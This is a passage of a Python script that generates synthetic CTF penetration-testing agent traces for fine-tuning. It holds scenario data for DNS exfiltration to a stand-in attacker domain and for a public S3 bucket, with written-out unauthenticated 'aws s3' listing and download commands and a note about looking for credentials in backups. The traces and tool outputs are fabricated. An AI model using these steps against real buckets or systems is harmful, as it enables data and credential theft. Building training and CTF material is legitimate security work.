                "interesting": "Many DNS A queries to *.exfil.attacker.com with hex-looking subdomains",
            },
        },
        "vulns": [
            {
                "service": "DNS channel",
                "cve": "CWE-319",
                "severity": "MEDIUM",
                "cvss": 5.0,
                "description": "Flag exfiltrated in hex-encoded DNS query labels to attacker-controlled domain",
                "exploit_refs": ["tshark", "python dns analysis"],
                "mitre_tactic": "TA0010-Exfiltration",
                "ctf_technique": "Extract subdomain labels → hex decode → reassemble flag",
            },
        ],
        "attack_chains": [
            {
                "chain_id": 1,
                "name": "DNS Exfil Recovery",
                "likelihood": "HIGH",
                "steps": [
                    {"step": 1, "technique": "Filter DNS queries in tshark", "cve": "CWE-319",
                     "tool": "tshark -r capture_dns.pcap -Y dns.qry.type==1 -T fields -e dns.qry.name",
                     "notes": "Extract all A query names"},
                    {"step": 2, "technique": "Identify pattern in subdomains", "cve": "CWE-319",
                     "tool": "python3 / grep",
                     "notes": "Subdomains are hex strings like 43544600 split across queries"},
                    {"step": 3, "technique": "Sort queries by sequence number embedded in subdomain", "cve": "CWE-319",
                     "tool": "python3",
                     "notes": "Format: <seq>-<hex_chunk>.exfil.attacker.com — sort by seq"},
                    {"step": 4, "technique": "Concatenate hex chunks and decode", "cve": "CWE-319",
                     "tool": "python3",
                     "notes": "full_hex = ''.join(chunks); bytes.fromhex(full_hex).decode()"},
                    {"step": 5, "technique": "Extract flag from decoded data", "cve": "CWE-319",
                     "tool": "python3 / grep",
                     "notes": "CTF{dns_1s_n0t_s3cur3}"},
                ],
                "mitigations": ["DNS filtering/monitoring", "DNSSEC", "Block outbound DNS to unknown resolvers"],
            },
        ],
        "privesc_vectors": [],
        "flag_location": "hex-encoded DNS subdomain queries in PCAP",
        "flag_hint": "Sort DNS queries by sequence, hex-decode subdomain labels",
        "difficulty": "medium",
    },

    # ── Cloud ─────────────────────────────────────────────────────────────────

    {
        "name": "ctf_cloud_s3_misconfig",
        "category": "cloud",
        "description": "Publicly readable S3 bucket containing flag file",
        "target": "ctf-bucket-a1b2c3.s3.amazonaws.com",
        "scope": ["ctf-bucket-a1b2c3.s3.amazonaws.com"],
        "task": "Find and read the flag stored in the misconfigured S3 bucket",
        "flag_format": "CTF{...}",
        "recon": {
            "open_ports": [
                {"port": "443", "service": "https", "product": "AWS S3", "version": ""},
            ],
            "os_guess": "AWS Cloud",
            "web_tech": {"AWS S3": "us-east-1"},
            "web_paths": ["/", "/?list-type=2"],
            "interesting_headers": {"x-amz-bucket-region": "us-east-1"},
        },
        "vulns": [
            {
                "service": "S3 bucket ACL",
                "cve": "CWE-732",
                "severity": "HIGH",
                "cvss": 7.5,
                "description": "S3 bucket has public READ ACL — unauthenticated listing and download of all objects",
                "exploit_refs": ["aws cli", "s3scanner", "s3enum"],
                "mitre_tactic": "TA0009-Collection",
                "ctf_technique": "aws s3 ls s3://ctf-bucket-a1b2c3 --no-sign-request → download flag.txt",
            },
        ],
        "attack_chains": [
            {
                "chain_id": 1,
                "name": "S3 Public Bucket → Flag Download",
                "likelihood": "HIGH",
                "steps": [
                    {"step": 1, "technique": "Discover bucket name from HTML/JS source or challenge description",
                     "cve": "CWE-732", "tool": "browser devtools / curl",
                     "notes": "Bucket name often in JS file: https://ctf-bucket-a1b2c3.s3.amazonaws.com"},
                    {"step": 2, "technique": "List bucket contents without credentials", "cve": "CWE-732",
                     "tool": "aws s3 ls s3://ctf-bucket-a1b2c3 --no-sign-request",
                     "notes": "Lists: flag.txt, backup.zip, config.json"},
                    {"step": 3, "technique": "Download flag.txt", "cve": "CWE-732",
                     "tool": "aws s3 cp s3://ctf-bucket-a1b2c3/flag.txt . --no-sign-request",
                     "notes": "File downloaded successfully"},
                    {"step": 4, "technique": "Also check backup.zip for additional flags/creds", "cve": "CWE-732",
                     "tool": "aws s3 cp + unzip",
                     "notes": "backup.zip may contain AWS credentials for further exploitation"},
                    {"step": 5, "technique": "Read flag", "cve": "CWE-732",
                     "tool": "cat flag.txt", "notes": "CTF{s3_bucketz_n33d_acl}"},
                ],
                "mitigations": ["Block public access at account level", "Review bucket ACLs", "Enable S3 access logging"],
            },
        ],
        "privesc_vectors": [],
        "flag_location": "flag.txt in public S3 bucket",
        "flag_hint": "aws s3 ls s3://ctf-bucket-a1b2c3 --no-sign-request",
        "difficulty": "easy",
    },
]


# ─── CTF-specific trace generators ───────────────────────────────────────────
# These mirror the shape of the generate_synthetic.py helpers so the JSONL
# output is compatible with the same fine-tuning pipelines.

def _generate_ctf_supervisor_turn(
    scenario: dict,
    from_phase: str,
    next_agent: str,
    base_time: datetime,
) -> dict:
    routing_rationale = {
        "INIT": f"New CTF challenge received. Category: {scenario.get('category','unknown')}. Routing to recon_agent for initial enumeration.",
        "RECON": "Recon complete. Routing to vuln_analyst to map weaknesses and CTF technique.",
        "VULN_ANALYSIS": "Vulnerabilities mapped. Routing to exploit_planner for attack chain construction.",
        "EXPLOIT_PLAN": "Exploit plan ready. Routing to privesc_pivot for post-exploitation or additional steps.",
        "PRIVESC_PIVOT": "Post-exploitation complete. Routing to reporter for flag capture summary.",
        "REPORTING": "Final report generated. CTF engagement complete.",
    }
    return {
        "schema_version": TRACE_SCHEMA_VERSION,
        "timestamp":      _random_timestamp(base_time),
        "run_id":         scenario.get("_run_id", "ctf_synthetic"),
        "target":         scenario["target"],
        "scope":          scenario["scope"],
        "phase":          f"SUPERVISOR_{from_phase}",
        "agent":          "supervisor",
        "input_summary":  {"from_phase": from_phase, "task": scenario["task"]},
        "output": {
            "phase":      f"SUPERVISOR_{from_phase}",
            "decision":   "ROUTE",
            "next_agent": next_agent,
            "rationale":  routing_rationale.get(from_phase, "Routing to next agent."),
            "scope_check": "in_scope",
            "ctf_category": scenario.get("category", "unknown"),
        },
        "tool_calls": [],
        "iteration":  {"INIT": 0, "RECON": 2, "VULN_ANALYSIS": 4, "EXPLOIT_PLAN": 6,
                       "PRIVESC_PIVOT": 8, "REPORTING": 10}.get(from_phase, 0),
        "synthetic": True,
        "ctf": True,
    }


def _generate_ctf_recon_turn(scenario: dict, base_time: datetime) -> dict:
    ports    = scenario["recon"].get("open_ports", [])
    web_tech = scenario["recon"].get("web_tech", {})
    file_info = scenario["recon"].get("file_info", {})
    bin_info  = scenario["recon"].get("binary_info", {})
    osint     = scenario["recon"].get("osint_surface", {})
    challenge = scenario["recon"].get("challenge_params", {})

    tool_calls: list[dict] = []

    if ports:
        nmap_out = "\n".join(
            f"{p['port']}/tcp open {p['service']} {p['product']} {p['version']}".strip()
            for p in ports
        )
        tool_calls.append({
            "tool": "run_nmap",
            "input": {"target": scenario["target"], "flags": "-sV -sC --open -T3"},
            "output": nmap_out,
        })

    if web_tech:
        tool_calls.append({
            "tool": "run_whatweb",
            "input": {"target": scenario["target"]},
            "output": ", ".join(f"{k}/{v}" for k, v in web_tech.items()),
        })

    if file_info:
        tool_calls.append({
            "tool": "run_file_exiftool",
            "input": {"file": scenario["target"]},
            "output": json.dumps(file_info),
        })

    if bin_info:
        tool_calls.append({
            "tool": "run_checksec",
            "input": {"file": scenario["target"]},
            "output": json.dumps(bin_info),
        })

    if osint:
        tool_calls.append({
            "tool": "run_sherlock",
            "input": {"username": osint.get("username", "unknown")},
            "output": json.dumps({"found": osint.get("platforms_to_check", [])}),
        })

    if challenge:
        tool_calls.append({
            "tool": "ctf_challenge_analysis",
            "input": {"challenge": scenario["task"]},
            "output": json.dumps(challenge),
        })

    return {
        "schema_version": TRACE_SCHEMA_VERSION,
        "timestamp":      _random_timestamp(base_time),
        "run_id":         scenario.get("_run_id", "ctf_synthetic"),
        "target":         scenario["target"],
        "scope":          scenario["scope"],
        "phase":          "RECON",
        "agent":          "recon_agent",
        "input_summary":  {"task": scenario["task"]},
        "output": {
            "phase":         "RECON",
            "target":        scenario["target"],
            "open_ports":    ports,
            "os_guess":      scenario["recon"].get("os_guess", "Unknown"),
            "web_tech":      web_tech,
            "file_info":     file_info,
            "binary_info":   bin_info,
            "osint_surface": osint,
            "challenge_params": challenge,
            "ctf_category":  scenario.get("category", "unknown"),
            "flag_format":   scenario.get("flag_format", "CTF{...}"),
            "recommended_next": "vuln_analyst",
        },
        "tool_calls": tool_calls,
        "iteration":  1,
        "synthetic":  True,
        "ctf":        True,
    }


def _generate_ctf_vuln_turn(scenario: dict, base_time: datetime) -> dict:
    vulns = scenario.get("vulns", [])
    return {
        "schema_version": TRACE_SCHEMA_VERSION,
        "timestamp":      _random_timestamp(base_time),
        "run_id":         scenario.get("_run_id", "ctf_synthetic"),
        "target":         scenario["target"],
        "scope":          scenario["scope"],
        "phase":          "VULN_ANALYSIS",
        "agent":          "vuln_analyst",
        "input_summary":  {"port_count": len(scenario["recon"].get("open_ports", []))},
        "output": {
            "phase":             "VULN_ANALYSIS",
            "target":            scenario["target"],
            "vulnerabilities":   vulns,
            "total_count":       len(vulns),
            "critical_count":    sum(1 for v in vulns if v["severity"] == "CRITICAL"),
            "high_count":        sum(1 for v in vulns if v["severity"] == "HIGH"),
            "ctf_technique":     vulns[0].get("ctf_technique", "") if vulns else "",
            "recommended_next":  "exploit_planner",
        },
        "tool_calls": [
            {
                "tool":   "run_searchsploit",
                "input":  {"query": vulns[0]["service"] if vulns else ""},
                "output": f"Found: {vulns[0].get('exploit_refs', ['none'])[0]}" if vulns else "No results",
            }
        ] if vulns else [],
        "iteration":  2,
        "synthetic":  True,
        "ctf":        True,
    }


def _generate_ctf_exploit_turn(scenario: dict, base_time: datetime) -> dict:
    chains = scenario.get("attack_chains", [])
    return {
        "schema_version": TRACE_SCHEMA_VERSION,
        "timestamp":      _random_timestamp(base_time),
        "run_id":         scenario.get("_run_id", "ctf_synthetic"),
        "target":         scenario["target"],
        "scope":          scenario["scope"],
        "phase":          "EXPLOIT_PLAN",
        "agent":          "exploit_planner",
        "input_summary":  {"vuln_count": len(scenario.get("vulns", []))},
        "output": {
            "phase":                "EXPLOIT_PLAN",
            "target":               scenario["target"],
            "attack_chains":        chains,
            "highest_impact_chain": 1 if chains else None,
            "flag_location":        scenario.get("flag_location", "unknown"),
            "flag_hint":            scenario.get("flag_hint", ""),
            "difficulty":           scenario.get("difficulty", "medium"),
            "recommended_next":     "privesc_pivot",
        },
        "tool_calls": [
            {
                "tool":   "run_searchsploit",
                "input":  {"query": chains[0]["steps"][0]["technique"][:40] if chains else "none"},
                "output": "CTF technique confirmed — see attack chain steps",
            }
        ] if chains else [],
        "iteration":  3,
        "synthetic":  True,
        "ctf":        True,
    }


def _generate_ctf_privesc_turn(scenario: dict, base_time: datetime) -> dict:
    vectors = scenario.get("privesc_vectors", [])
    category = scenario.get("category", "web")

    # For pwn/web categories privesc is the exploitation step itself
    phase_note = (
        "Buffer overflow / exploit execution" if category == "pwn"
        else "Flag capture step" if category in ("web", "crypto", "forensics", "rev", "osint", "misc", "network", "cloud")
        else "Post-exploitation"
    )

    return {
        "schema_version": TRACE_SCHEMA_VERSION,
        "timestamp":      _random_timestamp(base_time),
        "run_id":         scenario.get("_run_id", "ctf_synthetic"),
        "target":         scenario["target"],
        "scope":          scenario["scope"],
        "phase":          "PRIVESC_PIVOT",
        "agent":          "privesc_pivot",
        "input_summary":  {},
        "output": {
            "phase":                   "PRIVESC_PIVOT",
            "target":                  scenario["target"],
            "privesc_vectors":         vectors,
            "pivot_opportunities":     [],
            "lateral_movement_paths":  [],
            "phase_note":              phase_note,
            "flag_location":           scenario.get("flag_location", "unknown"),
            "recommended_next":        "reporter",
        },
        "tool_calls": [],
        "iteration":  4,
        "synthetic":  True,
        "ctf":        True,
    }


def _generate_ctf_reporter_turn(scenario: dict, base_time: datetime) -> dict:
    vulns    = scenario.get("vulns", [])
    chains   = scenario.get("attack_chains", [])
    category = scenario.get("category", "web").upper()

    critical = sum(1 for v in vulns if v["severity"] == "CRITICAL")
    high     = sum(1 for v in vulns if v["severity"] == "HIGH")
    medium   = sum(1 for v in vulns if v["severity"] == "MEDIUM")
    low      = sum(1 for v in vulns if v["severity"] == "LOW")

    vuln_rows = "\n".join(
        f"| {v['service']} | {v.get('cve','N/A')} | {v['severity']} | {v['cvss']} | {v['description'][:60]}... |"
        for v in vulns
    )

    chain_text = ""
    for c in chains:
        steps_md = "\n".join(
            f"  {s['step']}. **{s['technique']}** — `{s['tool']}`\n     _{s.get('notes','')}_"
            for s in c.get("steps", [])
        )
        chain_text += f"\n### Chain {c['chain_id']}: {c['name']} (Likelihood: {c['likelihood']})\n{steps_md}\n"

    mitre_items = "\n".join(
        f"- `{v.get('mitre_tactic','N/A')}` — {v['service']}"
        for v in vulns if v.get("mitre_tactic")
    )

    ctf_techniques = "\n".join(
        f"- **{v['service']}**: {v.get('ctf_technique', 'N/A')}"
        for v in vulns
    )

    report_md = f"""# CTF Challenge Report — {scenario['target']}

**Date:** {base_time.strftime('%Y-%m-%d')}  
**Category:** {category}  
**Difficulty:** {scenario.get('difficulty','unknown').upper()}  
**Challenge:** {scenario['task']}  
**Flag Format:** `{scenario.get('flag_format','CTF{{...}}')}`

---

## Summary

A {category} CTF challenge was analysed against `{scenario['target']}`.
The assessment identified **{len(vulns)} finding(s)** — {critical} CRITICAL, {high} HIGH, {medium} MEDIUM, {low} LOW.

**Flag Location:** {scenario.get('flag_location', 'Unknown')}  
**Key Hint:** `{scenario.get('flag_hint', 'N/A')}`

---

## Findings

| Service | CVE / CWE | Severity | CVSS | Description |
|---------|-----------|----------|------|-------------|
{vuln_rows if vuln_rows else '| N/A | N/A | N/A | N/A | No structured findings |'}

---

## CTF Techniques

{ctf_techniques if ctf_techniques else '_No specific CTF techniques recorded._'}

---

## Attack Chain

{chain_text if chain_text else '_No attack chains recorded._'}

---

## MITRE ATT&CK Mapping

{mitre_items if mitre_items else '_No MITRE mappings available._'}

---

## Mitigations

{chr(10).join(f"- **{c['name']}**: {'; '.join(c.get('mitigations', ['See best practices']))}" for c in chains) or '_See findings above._'}

---

_Report generated by Local-RedTeam-Swarm CTF trainer (synthetic trace)_
"""

    return {
        "schema_version": TRACE_SCHEMA_VERSION,
        "timestamp":      _random_timestamp(base_time),
        "run_id":         scenario.get("_run_id", "ctf_synthetic"),
        "target":         scenario["target"],
        "scope":          scenario["scope"],
        "phase":          "REPORTING",
        "agent":          "reporter",
        "input_summary":  {"total_vulns": len(vulns)},
        "output": {
            "phase":            "REPORTING",
            "report_markdown":  report_md,
            "findings_summary": {
                "critical": critical, "high": high,
                "medium": medium,     "low":  low,
                "info":    sum(1 for v in vulns if v["severity"] == "INFO"),
            },
            "top_risk":           vulns[0]["description"][:100] if vulns else "N/A",
            "flag_location":      scenario.get("flag_location", "unknown"),
            "difficulty":         scenario.get("difficulty", "medium"),
            "ctf_category":       scenario.get("category", "unknown"),
            "recommended_next":   "FINISH",
        },
        "tool_calls":  [],
        "iteration":   5,
        "synthetic":   True,
        "ctf":         True,
    }


def generate_ctf_trace(scenario: dict) -> list[dict]:
    """Generate a complete CTF engagement trace for a single scenario."""
    run_id   = f"ctf_{scenario['name']}_{uuid.uuid4().hex[:8]}"
    scenario = {**scenario, "_run_id": run_id}
    base_time = datetime.utcnow()

    turns = [
        _generate_ctf_supervisor_turn(scenario, "INIT",          "recon_agent",     base_time),
        _generate_ctf_recon_turn     (scenario,                                      base_time + timedelta(seconds=10)),
        _generate_ctf_supervisor_turn(scenario, "RECON",         "vuln_analyst",    base_time + timedelta(seconds=20)),
        _generate_ctf_vuln_turn      (scenario,                                      base_time + timedelta(seconds=30)),
        _generate_ctf_supervisor_turn(scenario, "VULN_ANALYSIS", "exploit_planner", base_time + timedelta(seconds=40)),
        _generate_ctf_exploit_turn   (scenario,                                      base_time + timedelta(seconds=50)),
        _generate_ctf_supervisor_turn(scenario, "EXPLOIT_PLAN",  "privesc_pivot",   base_time + timedelta(seconds=60)),
        _generate_ctf_privesc_turn   (scenario,                                      base_time + timedelta(seconds=70)),
        _generate_ctf_supervisor_turn(scenario, "PRIVESC_PIVOT", "reporter",        base_time + timedelta(seconds=80)),
        _generate_ctf_reporter_turn  (scenario,                                      base_time + timedelta(seconds=90)),
        _generate_ctf_supervisor_turn(scenario, "REPORTING",     "FINISH",          base_time + timedelta(seconds=100)),
    ]

    return turns


# ─── CLI ─────────────────────────────────────────────────────────────────────

@app.command()
def generate(
    count: int = typer.Option(
        20, "--count", "-n",
        help="Number of traces to generate (scenarios are cycled/shuffled)"),
    output: Path = typer.Option(
        TRACES_DIR / "ctf_batch.jsonl",
        "--output", "-o",
        help="Output JSONL file path"),
    categories: str = typer.Option(
        "all", "--categories",
        help="Comma-separated category names or 'all'. Available: web,pwn,crypto,forensics,rev,osint,misc,network,cloud"),
    seed: int = typer.Option(42, "--seed", help="Random seed for reproducibility"),
):
    """Generate synthetic CTF engagement traces for fine-tuning dataset creation."""
    random.seed(seed)

    console.print(f"\n[bold cyan]CTF Synthetic Trace Generator[/bold cyan]")
    console.print(f"Generating [bold]{count}[/bold] CTF traces → [bold]{output}[/bold]\n")

    if categories == "all":
        selected = CTF_SCENARIOS
    else:
        cats = {c.strip() for c in categories.split(",")}
        selected = [s for s in CTF_SCENARIOS if s.get("category") in cats]
        if not selected:
            available = sorted({s["category"] for s in CTF_SCENARIOS})
            console.print(f"[red]No scenarios found for categories: {cats}. Available: {available}[/red]")
            raise typer.Exit(1)

    all_records: list[dict] = []
    for i in track(range(count), description="Generating CTF traces..."):
        scenario = selected[i % len(selected)]
        scenario_copy = {**scenario}  # shallow copy (no port shuffle needed for CTF)
        trace = generate_ctf_trace(scenario_copy)
        all_records.extend(trace)

    output.parent.mkdir(parents=True, exist_ok=True)
    with jsonlines.open(output, mode="w") as writer:
        for record in all_records:
            writer.write(record)

    category_counts: dict[str, int] = {}
    for s in selected:
        c = s.get("category", "unknown")
        category_counts[c] = category_counts.get(c, 0) + 1

    console.print(f"\n[green]✓ Written {len(all_records)} trace records ({count} CTF engagements)[/green]")
    console.print(f"[green]✓ Output: {output}[/green]")
    console.print(f"\n[bold]Scenario pool:[/bold]")
    for cat, cnt in sorted(category_counts.items()):
        console.print(f"  [cyan]{cat}[/cyan]  ({cnt} scenario template{'s' if cnt != 1 else ''})")
    console.print(f"\n[dim]Mix with generate_synthetic.py output for combined pentest+CTF training data.[/dim]\n")


@app.command("list-scenarios")
def list_scenarios():
    """List all available CTF scenario names and categories."""
    console.print("\n[bold]Available CTF Scenarios:[/bold]\n")
    for s in CTF_SCENARIOS:
        vuln_count = len(s.get("vulns", []))
        console.print(
            f"  [cyan]{s['name']}[/cyan]  "
            f"[dim][{s.get('category','?').upper()}][/dim]  "
            f"{s['description']}  "
            f"({vuln_count} vuln, difficulty: {s.get('difficulty','?')})"
        )
    console.print("")


if __name__ == "__main__":
    app()
